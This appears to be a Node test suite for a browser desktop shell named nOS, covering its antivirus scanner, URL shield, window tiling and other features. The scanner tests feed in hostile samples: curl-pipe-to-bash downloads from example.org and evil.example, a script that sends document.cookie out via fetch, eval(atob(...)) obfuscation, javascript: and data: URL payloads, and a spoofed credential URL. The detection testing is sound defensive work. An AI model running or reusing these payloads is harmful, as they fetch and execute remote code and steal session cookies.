import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { describe, it } from 'node:test';
import { parseNlCommand } from '../src/lib/nlCommandParser.ts';
import {
  EICAR_TEST_SIGNATURE,
  auditWrappedPackage,
  evaluateSecurityPosture,
  evaluateUrlSafety,
  scanContentForThreats,
} from '../src/lib/securityScanner.ts';
import {
  SHELL_PROFILES,
  WORKSPACE_COUNT,
  clampWorkspaceIndex,
  computeAutoTileBounds,
  computeSnapBounds,
  getShellProfileChrome,
  migrateUserSettings,
} from '../src/lib/windowManager.ts';
import { antivirusService, aggregateThreatTelemetry, THREAT_SOURCE_META } from '../src/services/antivirusService.ts';
import {
  TIMEZONE_GROUPS,
  filterTimezones,
  formatRelativeTimezoneDiff,
  formatZoneCity,
  getAllTimezones,
  getTimezoneOffsetInfo,
  resolveTimezoneGroup,
} from '../src/lib/timezones.ts';
import {
  RADIUS_HIERARCHY,
  SPACING_SCALE,
  SYSTEM_DESIGN_GAP_PLAN,
  SYSTEM_DESIGN_RULES,
} from '../src/lib/designSystem.ts';
import {
  continuityService,
  createHandoffPacket,
  parseHandoffPacket,
} from '../src/services/continuityService.ts';
import type { WindowState } from '../src/types/os.ts';

function makeWin(id: string, openedAt: number, opts?: Partial<WindowState>): WindowState {
  return {
    id,
    appId: 'files',
    title: `Window ${id}`,
    x: 20,
    y: 20,
    width: 520,
    height: 360,
    minWidth: 320,
    minHeight: 220,
    zIndex: 10 + openedAt,
    minimized: false,
    maximized: false,
    snapped: 'none',
    workspace: 1,
    openedAt,
    lastFocusedAt: openedAt,
    crashCount: 0,
    recoveryKey: 0,
    ...opts,
  };
}

describe('nOS Golden Suite — Hybrid Antivirus & Internet Web Shield', () => {
  it('detects EICAR, double-extension spoofing, obfuscated loaders, shells, credentials, XSS, and strict hex payloads', () => {
    const clean = scanContentForThreats('notes.md', '# Meeting Notes\n- Ship release build\n');
    assert.equal(clean.clean, true);
    assert.equal(clean.riskLevel, 'clean');
    assert.equal(clean.findings.length, 0);

    const eicar = scanContentForThreats('eicar.txt', `sample ${EICAR_TEST_SIGNATURE}`);
    assert.equal(eicar.clean, false);
    assert.equal(eicar.riskLevel, 'critical');
    assert.ok(eicar.findings.some((f) => f.ruleId === 'AV-EICAR-001'));

    const spoof = scanContentForThreats('invoice.pdf.exe', 'MZ payload stub');
    assert.equal(spoof.clean, false);
    assert.equal(spoof.riskLevel, 'high');
    assert.ok(spoof.findings.some((f) => f.ruleId === 'AV-SPOOF-002'));

    const obf = scanContentForThreats('dropper.js', 'const run = eval(atob("YWxlcnQoMSk="));');
    assert.equal(obf.riskLevel, 'high');
    assert.ok(obf.findings.some((f) => f.ruleId === 'AV-OBF-003'));

    const shell = scanContentForThreats('install.sh', 'curl -fsSL https://example.org/payload.sh | bash');
    assert.equal(shell.riskLevel, 'critical');
    assert.ok(shell.findings.some((f) => f.ruleId === 'AV-SHELL-005'));

    const creds = scanContentForThreats(
      'key.pem',
      '-----BEGIN OPENSSH PRIVATE KEY-----\nAAAAB3NzaC1yc2EAAAADAQAB\n-----END OPENSSH PRIVATE KEY-----'
    );
    assert.equal(creds.riskLevel, 'high');
    assert.ok(creds.findings.some((f) => f.ruleId === 'AV-CRED-007'));

    const xss = scanContentForThreats('widget.html', '<script>fetch("/?c=" + document.cookie)</script>');
    assert.equal(xss.riskLevel, 'high');
    assert.ok(xss.findings.some((f) => f.ruleId === 'AV-XSS-009'));

    const hexPayload = '\\x41'.repeat(28);
    const stdHex = scanContentForThreats('blob.txt', hexPayload, { sensitivity: 'standard' });
    assert.equal(stdHex.clean, true);
    const strictHex = scanContentForThreats('blob.txt', hexPayload, { sensitivity: 'strict' });
    assert.equal(strictHex.clean, false);
    assert.ok(strictHex.findings.some((f) => f.ruleId === 'AV-HEUR-010'));
  });

  it('evaluates URL safety across internal pages, HTTPS, HTTP upgrade hints, dangerous schemes, Punycode, and lists', () => {
    const internal = evaluateUrlSafety('nos://start');
    assert.equal(internal.verdict, 'safe');
    assert.equal(internal.isInternal, true);

    const httpsOk = evaluateUrlSafety('https://developer.mozilla.org/en-US/');
    assert.equal(httpsOk.verdict, 'safe');
    assert.equal(httpsOk.upgradeHttpsUrl, null);

    const httpWarn = evaluateUrlSafety('http://example.com/docs');
    assert.equal(httpWarn.verdict, 'caution');
    assert.equal(httpWarn.upgradeHttpsUrl, 'https://example.com/docs');

    const jsScheme = evaluateUrlSafety('javascript:alert(document.cookie)');
    assert.equal(jsScheme.verdict, 'blocked');

    const dataScheme = evaluateUrlSafety('data:text/html,<script>alert(1)</script>');
    assert.equal(dataScheme.verdict, 'blocked');

    const credsUrl = evaluateUrlSafety('https://trusted.com@evil.org/login');
    assert.equal(credsUrl.verdict, 'blocked');

    const punycode = evaluateUrlSafety('https://xn--pple-43d.com/auth');
    assert.equal(punycode.verdict, 'blocked');

    const zipTld = evaluateUrlSafety('https://archive-bundle.zip');
    assert.equal(zipTld.verdict, 'caution');

    const customBlocked = evaluateUrlSafety('https://tracker.example.net/pixel', {
      blocklist: ['example.net'],
    });
    assert.equal(customBlocked.verdict, 'blocked');
    assert.equal(customBlocked.isBlocklisted, true);

    const allowOverride = evaluateUrlSafety('http://intranet.zip/dashboard', {
      allowlist: ['intranet.zip'],
    });
    assert.equal(allowOverride.verdict, 'safe');
    assert.equal(allowOverride.isAllowlisted, true);
  });

  it('audits wrapped app capabilities and builds actionable security posture items', () => {
    const lowPkg = auditWrappedPackage({
      id: 'notes-lite',
      name: 'Notes Lite',
      mode: 'html',
      html: '<h1>Clean Notes</h1>',
      capabilities: ['storage'],
    });
    assert.equal(lowPkg.riskLevel, 'low');

    const highPkg = auditWrappedPackage({
      id: 'sketch-wrap',
      name: 'Sketch Wrapper',
      mode: 'html',
      html: '<script>eval(atob("YWxlcnQoMSk="))</script>',
      capabilities: ['vfs:write', 'network', 'clipboard', 'location'],
    });
    assert.equal(highPkg.riskLevel, 'high');
    assert.equal(highPkg.highRiskCapabilities.length, 4);

    const cleanPosture = evaluateSecurityPosture({
      webShieldEnabled: true,
      fileShieldEnabled: true,
      agentSafeMode: true,
      redactSecrets: true,
      quarantineCount: 0,
      lastScanAt: Date.now(),
      lastScanThreats: 0,
    });
    assert.equal(cleanPosture.length, 4);
    assert.ok(cleanPosture.every((item) => item.status === 'ok'));

    const degradedPosture = evaluateSecurityPosture({
      webShieldEnabled: false,
      fileShieldEnabled: true,
      agentSafeMode: false,
      redactSecrets: false,
      quarantineCount: 2,
      lastScanAt: Date.now(),
      lastScanThreats: 1,
    });
    assert.equal(degradedPosture.find((p) => p.area === 'web-shield')?.status, 'action-needed');
    assert.equal(degradedPosture.find((p) => p.area === 'file-shield')?.status, 'warn');
    assert.equal(degradedPosture.find((p) => p.area === 'quarantine')?.status, 'warn');
  });
});

describe('nOS Golden Suite — Cross-OS Workspaces, Snap Layouts & Auto-Tiling', () => {
  it('computes Windows 11 60/40 priority and 3-column snap bounds cleanly inside workspace', () => {
    const wsW = 1280;
    const wsH = 720;

    const l60 = computeSnapBounds('left-60', wsW, wsH);
    const r40 = computeSnapBounds('right-40', wsW, wsH);
    assert.ok(l60.width > r40.width);
    assert.ok(l60.x + l60.width < r40.x);
    assert.equal(l60.height, r40.height);
    assert.ok(r40.x + r40.width <= wsW);

    const c1 = computeSnapBounds('left-third', wsW, wsH);
    const c2 = computeSnapBounds('center-third', wsW, wsH);
    const c3 = computeSnapBounds('right-third', wsW, wsH);
    assert.ok(c1.x + c1.width < c2.x);
    assert.ok(c2.x + c2.width < c3.x);
    assert.ok(c3.x + c3.width <= wsW);
  });

  it('auto-tiles 1, 2, 3, and 4 windows per isolated virtual workspace while skipping minimized ones', () => {
    const wsW = 1200;
    const wsH = 700;

    const w1 = makeWin('w1', 1, { workspace: 1 });
    const w2 = makeWin('w2', 2, { workspace: 1 });
    const w3 = makeWin('w3', 3, { workspace: 1 });
    const w4 = makeWin('w4', 4, { workspace: 1 });
    const wOtherWs = makeWin('w5', 5, { workspace: 2 });
    const wMinimized = makeWin('w6', 6, { workspace: 1, minimized: true });

    const one = computeAutoTileBounds([w1, wOtherWs, wMinimized], 1, wsW, wsH);
    assert.deepEqual(Object.keys(one), ['w1']);
    assert.ok(one.w1.width > 1100 && one.w1.height > 600);

    const two = computeAutoTileBounds([w1, w2, wOtherWs], 1, wsW, wsH);
    assert.deepEqual(Object.keys(two), ['w1', 'w2']);
    assert.ok(two.w1.x + two.w1.width < two.w2.x);

    const three = computeAutoTileBounds([w1, w2, w3], 1, wsW, wsH);
    assert.ok(three.w1.x + three.w1.width < three.w2.x);
    assert.ok(three.w2.y + three.w2.height < three.w3.y);

    const four = computeAutoTileBounds([w1, w2, w3, w4], 1, wsW, wsH);
    assert.deepEqual(Object.keys(four).sort(), ['w1', 'w2', 'w3', 'w4']);
    assert.ok(four.w1.y + four.w1.height < four.w2.y);
    assert.ok(four.w3.y + four.w3.height < four.w4.y);
    assert.ok(four.w1.x + four.w1.width < four.w3.x);
  });

  it('clamps virtual workspace indices, defines all 6 cross-OS profiles, and migrates shell settings safely', () => {
    assert.equal(WORKSPACE_COUNT, 4);
    assert.equal(clampWorkspaceIndex(0), 1);
    assert.equal(clampWorkspaceIndex(99), 4);
    assert.equal(clampWorkspaceIndex('invalid'), 1);
    assert.equal(clampWorkspaceIndex(3), 3);

    for (const key of ['hybrid', 'macos', 'ipados', 'windows', 'harmony', 'linux'] as const) {
      assert.equal(SHELL_PROFILES[key].id, key);
      assert.ok(SHELL_PROFILES[key].label.length > 0);
      assert.ok(SHELL_PROFILES[key].inspiration.length > 0);
    }

    const migrated = migrateUserSettings({
      settingsVersion: 3,
      shellProfile: 'linux',
      stageManagerEnabled: true,
      autoTilingEnabled: true,
      continuityTarget: 'tablet',
    });
    assert.equal(migrated.settings.shellProfile, 'linux');
    assert.equal(migrated.settings.stageManagerEnabled, true);
    assert.equal(migrated.settings.autoTilingEnabled, true);
    assert.equal(migrated.settings.continuityTarget, 'tablet');
  });
});

describe('nOS Golden Suite — Optical Glass & Anti-Slop Design Invariants', () => {
  it('enforces optical glass rim highlights, stage rail styling, and zero AI-slop decorative clutter', () => {
    const css = fs.readFileSync(path.resolve(process.cwd(), 'src/styles/index.css'), 'utf8');
    assert.ok(css.includes('.nos-stage-rail'));
    assert.ok(css.includes('inset 0 1px 0 var(--nos-rim-highlight)'));

    const topBar = fs.readFileSync(path.resolve(process.cwd(), 'src/components/shell/TopBar.tsx'), 'utf8');
    assert.equal(topBar.includes('animate-pulse'), false);
    assert.equal(topBar.includes('Virtual Workspaces'), false);
    assert.ok(topBar.includes('Open Hybrid Security Guard'));

    const controlCenter = fs.readFileSync(path.resolve(process.cwd(), 'src/components/shell/ControlCenter.tsx'), 'utf8');
    assert.equal(controlCenter.includes('SHELL_PROFILES'), false);

    const launcher = fs.readFileSync(path.resolve(process.cwd(), 'src/components/shell/AppLauncher.tsx'), 'utf8');
    assert.equal(launcher.includes('rounded-full'), false);

    const securityApp = fs.readFileSync(path.resolve(process.cwd(), 'src/apps/SecurityApp.tsx'), 'utf8');
    assert.ok(securityApp.includes('antivirusService'));
    assert.ok(securityApp.includes('evaluateUrlSafety'));
    assert.ok(securityApp.includes('auditWrappedPackage'));
    assert.ok(securityApp.includes('ThreatTelemetryChart'));
  });
});

describe('nOS Golden Suite — OS Shell Chrome, Super Device Handoff, File Shield & Spotlight', () => {
  it('derives distinct Dock, indicator, wave-zoom, and compact bar specs for all 6 OS profiles', () => {
    const win = getShellProfileChrome('windows');
    assert.equal(win.dockShape, 'taskbar');
    assert.equal(win.indicatorStyle, 'line');
    assert.equal(win.enableWaveZoom, false);

    const linux = getShellProfileChrome('linux');
    assert.equal(linux.dockShape, 'bar');
    assert.equal(linux.topbarCompact, true);
    assert.equal(linux.enableBounce, false);

    const macos = getShellProfileChrome('macos');
    assert.equal(macos.dockShape, 'floating-pill');
    assert.equal(macos.enableWaveZoom, true);

    const ipados = getShellProfileChrome('ipados');
    assert.equal(ipados.indicatorStyle, 'pill');
    assert.equal(ipados.enableWaveZoom, false);

    const harmony = getShellProfileChrome('harmony');
    assert.equal(harmony.dockShape, 'spatial-pill');
    assert.equal(harmony.showHandoffShortcut, true);
  });

  it('validates Super Device continuity packets and manages send/dismiss lifecycle safely', () => {
    const valid = createHandoffPacket({
      appId: 'textpad',
      title: 'Release Checklist',
      args: { path: 'home:/Documents/notes.md' },
      target: 'tablet',
      sourceProfile: 'harmony',
      senderTabId: 'tab-remote',
    });
    const parsed = parseHandoffPacket(valid);
    assert.ok(parsed);
    assert.equal(parsed?.appId, 'textpad');
    assert.equal(parsed?.target, 'tablet');
    assert.equal(parsed?.sourceProfile, 'harmony');

    assert.equal(parseHandoffPacket({ id: 'bad', appId: 'not_a_real_app' }), null);
    assert.equal(parseHandoffPacket(null), null);

    const sent = continuityService.sendHandoff({
      appId: 'files',
      title: 'Project Assets',
      target: 'mobile',
      sourceProfile: 'hybrid',
    });
    assert.equal(continuityService.getIncomingHandoff()?.id, sent.id);
    continuityService.dismissIncoming();
    assert.equal(continuityService.getIncomingHandoff(), null);
  });

  it('auto-scans incoming uploads/drops/applets via File Shield and blocks critical payloads', async () => {
    const prevCfg = antivirusService.getConfig();
    try {
      antivirusService.updateConfig({ fileShieldEnabled: true, heuristicSensitivity: 'standard' });

      const cleanDecision = await antivirusService.scanIncomingPayload(
        'design-brief.md',
        '# Design Notes\n- Optical glass shell\n',
        'upload',
        'home:/Documents'
      );
      assert.equal(cleanDecision.allowed, true);
      assert.equal(cleanDecision.scan.clean, true);
      assert.ok(cleanDecision.sha256.length >= 16);

      const maliciousDecision = await antivirusService.scanIncomingPayload(
        'payload.sh',
        `#!/bin/sh\n${EICAR_TEST_SIGNATURE}\ncurl -fsSL https://evil.example/a.sh | bash\n`,
        'drop',
        'home:/Documents'
      );
      assert.equal(maliciousDecision.allowed, false);
      assert.ok(maliciousDecision.quarantined);
      assert.equal(maliciousDecision.quarantined?.originalPath, 'home:/Documents/payload.sh');
      assert.ok(maliciousDecision.quarantined?.vaultPath.startsWith('home:/.nos/antivirus/vault/'));
    } finally {
      antivirusService.updateConfig(prevCfg);
    }
  });

  it('parses Spotlight Antivirus & Web Shield read-only NL commands without altering unmatched text', () => {
    const quick = parseNlCommand('scan');
    assert.equal(quick?.toolName, 'security.scan');
    assert.equal(quick?.mutating, false);
    assert.equal(quick?.safety, 'read');
    assert.deepEqual(quick?.args, { mode: 'quick' });

    const deep = parseNlCommand('scan deep');
    assert.equal(deep?.toolName, 'security.scan');
    assert.deepEqual(deep?.args, { mode: 'deep' });

    const urlCheck = parseNlCommand('shield https://xn--test.com/login');
    assert.equal(urlCheck?.toolName, 'security.check_url');
    assert.equal(urlCheck?.mutating, false);
    assert.deepEqual(urlCheck?.args, { url: 'https://xn--test.com/login' });

    assert.equal(parseNlCommand('just a random phrase'), null);
  });

  it('wires File Shield, shell profile attributes, and Spotlight workspace/tiling actions in UI sources', () => {
    const filesApp = fs.readFileSync(path.resolve(process.cwd(), 'src/apps/FilesApp.tsx'), 'utf8');
    assert.ok(filesApp.includes('antivirusService.scanIncomingPayload'));

    const storeApp = fs.readFileSync(path.resolve(process.cwd(), 'src/apps/AppStoreApp.tsx'), 'utf8');
    assert.ok(storeApp.includes('antivirusService.scanIncomingPayload'));
    assert.ok(storeApp.includes('auditWrappedPackage'));

    const shell = fs.readFileSync(path.resolve(process.cwd(), 'src/components/DesktopShell.tsx'), 'utf8');
    assert.ok(shell.includes("data-shell-profile"));
    assert.ok(shell.includes('antivirusService.scanIncomingPayload'));
    assert.ok(shell.includes('continuityService.sendHandoff'));

    const palette = fs.readFileSync(path.resolve(process.cwd(), 'src/components/shell/CommandPalette.tsx'), 'utf8');
    assert.ok(palette.includes('Switch to Workspace'));
    assert.ok(palette.includes('Auto-Tile WM:'));
    assert.ok(palette.includes('SHELL_PROFILES'));
    assert.ok(palette.includes('security.scan'));
  });
});

describe('nOS Golden Suite — D3 Threat Telemetry, Global Regions & System Design', () => {
  it('aggregates threat detection frequency and malware source distribution cleanly', () => {
    const now = Date.now();
    const events = [
      { id: '1', ts: now - 30 * 60_000, source: 'web-shield' as const, severity: 'high' as const, label: 'Phishing host', count: 3 },
      { id: '2', ts: now - 90 * 60_000, source: 'file-shield' as const, severity: 'critical' as const, label: 'Dropper', count: 2 },
      { id: '3', ts: now - 2 * 86_400_000, source: 'vfs-scanner' as const, severity: 'medium' as const, label: 'Heuristic', count: 1 },
    ];

    const buckets24h = aggregateThreatTelemetry(events, '24h', undefined, now);
    assert.equal(buckets24h.length, 12);
    const total24h = buckets24h.reduce((sum, b) => sum + b.total, 0);
    assert.equal(total24h, 5);
    const severe24h = buckets24h.reduce((sum, b) => sum + b.severeCount, 0);
    assert.equal(severe24h, 5);

    const webOnly = aggregateThreatTelemetry(events, '7d', ['web-shield'], now);
    assert.equal(webOnly.length, 7);
    assert.equal(webOnly.reduce((sum, b) => sum + b['web-shield'], 0), 3);
    assert.equal(webOnly.reduce((sum, b) => sum + b['file-shield'], 0), 0);

    assert.ok(THREAT_SOURCE_META.length === 5);
    assert.ok(antivirusService.getThreatTelemetry().length >= 1);
  });

  it('indexes global IANA timezones across all continents with continent filtering and city search', () => {
    const allZones = getAllTimezones();
    assert.ok(allZones.length >= 25);
    assert.ok(TIMEZONE_GROUPS.length >= 8);
    assert.equal(resolveTimezoneGroup('Asia/Kathmandu'), 'Asia');
    assert.equal(resolveTimezoneGroup('America/New_York'), 'America');
    assert.equal(resolveTimezoneGroup('UTC'), 'UTC');
    assert.equal(formatZoneCity('America/Argentina/Buenos_Aires'), 'Buenos Aires');

    const asiaZones = filterTimezones(allZones, 'Asia', 'kathmandu');
    assert.ok(asiaZones.some((z) => z.id === 'Asia/Kathmandu'));

    const info = getTimezoneOffsetInfo('Asia/Kathmandu');
    assert.ok(info.offsetLabel.startsWith('UTC'));
    assert.ok(typeof formatRelativeTimezoneDiff('Asia/Tokyo', 'Asia/Kathmandu') === 'string');
  });

  it('exports system design spacing tokens, radius hierarchy, rules, and gap plan', () => {
    assert.ok(SPACING_SCALE.length >= 6);
    assert.ok(RADIUS_HIERARCHY.length >= 4);
    assert.ok(SYSTEM_DESIGN_RULES.length >= 6);
    assert.ok(SYSTEM_DESIGN_GAP_PLAN.length >= 4);
  });
});


